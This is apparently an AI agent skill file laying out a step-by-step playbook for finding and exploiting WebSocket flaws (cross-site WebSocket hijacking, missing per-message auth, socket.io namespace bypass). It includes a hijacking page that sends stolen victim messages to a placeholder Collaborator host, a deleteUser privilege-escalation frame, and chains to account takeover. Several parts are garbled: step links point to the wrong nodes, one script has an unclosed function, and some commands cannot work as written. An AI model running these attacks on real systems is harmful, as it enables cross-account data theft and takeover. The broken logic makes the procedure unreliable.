---
name: hunt-websocket
description: "Hunt WebSocket vulnerabilities — Cross-Site WebSocket Hijacking (CSWSH), missing/weak Origin validation on the WS handshake, no per-message authentication, message tampering, socket.io namespace/room authorization bypass, and handshake-layer Upgrade smuggling. Use when target has WebSocket endpoints (ws:// or wss://), socket.io / SignalR / Phoenix Channels, real-time features, chat, live dashboards, notifications, or trading platforms."
sources: hackerone_public, portswigger_research, cve
report_count: 11
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "WebSocket endpoints (ws:// or wss://) or socket.io/SignalR/Phoenix Channels"
  - "Real-time features: chat, live dashboards, notifications, trading platforms"
  - "Cookie-based authentication on WebSocket handshake"
requires:
  - "Target serves WebSocket connections with authentication"
  - "Application has privileged state-changing actions via WebSocket"
skip_if:
  - "No WebSocket endpoints detected"
  - "WebSockets are public read-only with no authentication"
  - "All sensitive WS actions require per-frame tokens"
related_skills:
  hunt-csrf: "CSWSH can steal session tokens for CSRF chain"
  hunt-ato: "CSWSH with session token leads to account takeover"
  hunt-auth-bypass: "WebSocket auth bypass chains to authentication skills"

## GRAPH

### 1. DETECT_WS_ENDPOINTS
type: probe
action: "Discover WebSocket endpoints and handshake URLs"
run: |
  cat > /tmp/ws_endpoints.txt << 'EOF'
  # Find WS connections in JS
  grep -rE "new WebSocket|io\\(|io\\.connect|socket\\.io|new SockJS|signalr|Phoenix\\.Socket|wss?://" recon/$TARGET/ --include="*.js" 2>/dev/null |
  grep -oE "(wss?://[^'\"]+|/[a-zA-Z0-9/_.-]*socket[^'\"]*|/signalr[^'\"]*|/cable\\b)" | sort -u
  
  # Probe handshake support
  curl -sI -o /dev/null -w "%{http_code}\n" \
    -H "Connection: Upgrade" -H "Upgrade: websocket" \
    -H "Sec-WebSocket-Version: 13" \
    -H "Sec-WebSocket-Key: $(head -c16 /dev/urandom | base64)" \
    "https://$TARGET/ws"
  EOF
pass: "WebSocket endpoints found AND handshake 101 received" → 2. CHECK_HANDSHAKE_AUTH
fail: "No WS endpoints OR handshake fails" → 6. NOT_VULNERABLE
note: "Discovery phase identifies targets and confirms WS protocol support"

### 2. CHECK_HANDSHAKE_AUTH
type: detect
action: "Verify handshake authentication model and CSRF protection"
run: |
  cat > /tmp/auth_check.sh << 'EOF'
  # Check for ambient cookie authentication
  curl -sI "https://$TARGET/ws" -c /tmp/cookies.txt |
    grep -i "set-cookie" | head -c 1 |
    cut -d';' -f1 | cut -d'=' -f2 > /tmp/session_cookie
  
  # Check for per-connection tokens in handshake
  curl -s "https://$TARGET/ws?token=TEST" -c /tmp/token_test |
    grep -i "401|403" > /dev/null && echo "TOKEN_DETECTED" || echo "NO_TOKEN"
  EOF
pass: "Cookie authentication present AND NO per-connection token" → 3. PROBE_CSW_SH
fail: "Per-connection token required OR no auth" → 5. NOT_VULNERABLE
note: "CSWSH requires ambient cookie + no CSRF token + missing Origin enforcement"

### 3. PROBE_CSW_SH
type: probe
action: "Test Origin enforcement for CSWSH vulnerability"
run: |
  cat > /tmp/cswsh_probe.html << 'EOF'
  <!doctype html>
  <pre id="out"></pre><script>
  var ws = new WebSocket("wss://TARGET/ws");
  ws.onopen = function(){ log("101 opened from attacker origin"); };
  ws.onmessage = function(e){ log("DATA: "+e.data); };
  ws.onerror = function(e){ log("ERR: "+e);
  function log(s){document.getElementById("out").textContent += s+"\n";}
  </script>
  EOF
pass: "101 from foreign Origin received AND data from different account received" → 4. WRITE_FINDING_CSW_SH
fail: "Origin blocked OR no data received" → 5. NOT_VULNERABLE
note: "Must confirm cross-site data exfil via OAST/Collaborator in validation"

### 4. WRITE_FINDING_CSW_SH
type: report
severity: High
title: "CSWSH — WebSocket Hijacking on $ENDPOINT"
evidence:
  - "screenshot of PoC HTML receiving victim data from different account"
  - "OAST/Collaborator confirmation of data exfil"
  - "absence of Origin enforcement in WS handshake"
note: "Critical if session/refresh token exfil leads to ATO; High for real-time data theft"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "WebSocket protected or authentication prevents exploit"

### 6. CHECK_PER_MESSAGE_AUTH
type: detect
action: "Test if individual WS frames require authentication"
run: |
  cat > /tmp/msg_auth_test.sh << 'EOF'
  # Unauthenticated privileged action test
  curl -s -X POST "https://$TARGET/ws" \
    -H "Content-Type: application/json" \
    -d '{"action":"deleteUser","userId":999}' |
    grep -i "deleted|success" > /dev/null && echo "PRIVILEGED_NO_AUTH"
  EOF
pass: "Privileged action succeeds without auth" → 7. WRITE_FINDING_MSG_AUTH
fail: "Auth required per frame" → 9. NOT_VULNERABLE
note: "Handshake auth ≠ per-message auth"

### 7. WRITE_FINDING_MSG_AUTH
type: report
severity: Critical
title: "Missing per-message WebSocket authentication"
evidence:
  - "Successful privileged frame without authentication"
  - "Comparison with unauthenticated client showing same result"
note: "Allows privilege escalation and admin actions"

### 8. CHECK_NAMESPACE_AUTH
type: probe
action: "Test socket.io namespace/room authorization bypass"
run: |
  cat > /tmp/namespace_test.sh << 'EOF'
  # Connect to admin namespace without proper auth
  wscat -c "wss://TARGET/socket.io/?EIO=4&transport=websocket" \
    --header "Cookie: session=LOW_PRIV" \
    --send "40/admin," \
    --expect "40/admin,"{}""
  EOF
pass: "Access to privileged namespace confirmed" → 10. WRITE_FINDING_NS
fail: "Namespace access denied" → 9. NOT_VULNERABLE
note: "Must send proper Engine.IO CONNECT packet, not URL param"

### 9. NOT_VULNERABLE
type: report
severity: none
action: "WebSocket authentication prevents exploit"

### 10. WRITE_FINDING_NS
type: report
severity: High
title: "Socket.io namespace authorization bypass"
evidence:
  - "Successful connection to privileged namespace from low-priv account"
  - "Captured events from other users/rooms"
note: "Enables cross-tenant data exfiltration"

## PAYLOADS

### CSWSH PoC
```html
<!doctype html>
<html><body><pre id="out"></pre><script>
var marker = "CSWSH-" + Math.random().toString(36).slice(2);
var ws = new WebSocket("wss://TARGET/ws");
ws.onopen = function(){
  ws.send(JSON.stringify({type:"subscribe", channel:"user_notifications", _m:marker}));
};
ws.onmessage = function(e){
  var data = JSON.parse(e.data);
  // Exfil to Collaborator/OAST
  fetch('https://COLLAB_ID.oastify.com/webhook?d='+encodeURIComponent(JSON.stringify({marker, data: e.data})));
};
ws.onerror = function(e){ console.error(e); };
</script></body></html>
```

### Privilege Escalation Frame
```json
{"action":"deleteUser","userId":999,"admin":true}
```

### Namespace Join Request
```json
{ "type": "event", "namespace": "admin", "payload": { "room": "user_999_private" } }
```

## VALIDATION

Before reporting, confirm ALL three:
1. WebSocket endpoints exist and accept connections from unauthorized origins
2. Authentication occurs via ambient credentials (cookies) without per-connection tokens
3. Real impact demonstrated: data from different account received OR privileged action succeeds without auth

False positives:
- 101 response alone without data exfil = NOT a finding
- Self-origin connection with same account = NOT cross-site exploitation
- Accepted-but-ignored frames = NO impact, not a finding

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| CSWSH confirmed | hunt-ato | Steal session token → complete account takeover |
| CSWSH confirmed | hunt-csrf | Exfil session token for CSRF attacks on other endpoints |
| No per-message auth | hunt-priv-esc | Escalate to admin privileges via WS frames |
| Namespace bypass | hunt-websocket | Cross-tenant data exfil from other accounts |
| Message tampering | hunt-financial | Modify transaction amounts in real-time |

## REFERENCES

- PortSwigger Web Security Academy: "Cross-site WebSocket hijacking" lab (research reference)
- Christian Schneider CSWSH write-up (2013) - original disclosure
- CVE-2020-7662: websocket-extensions ReDoS (handshake attack surface)
- CVE-2024-37890: ws library DoS (handshake parser vulnerability)
- Socket.io Engine.IO documentation: namespace protocol specification
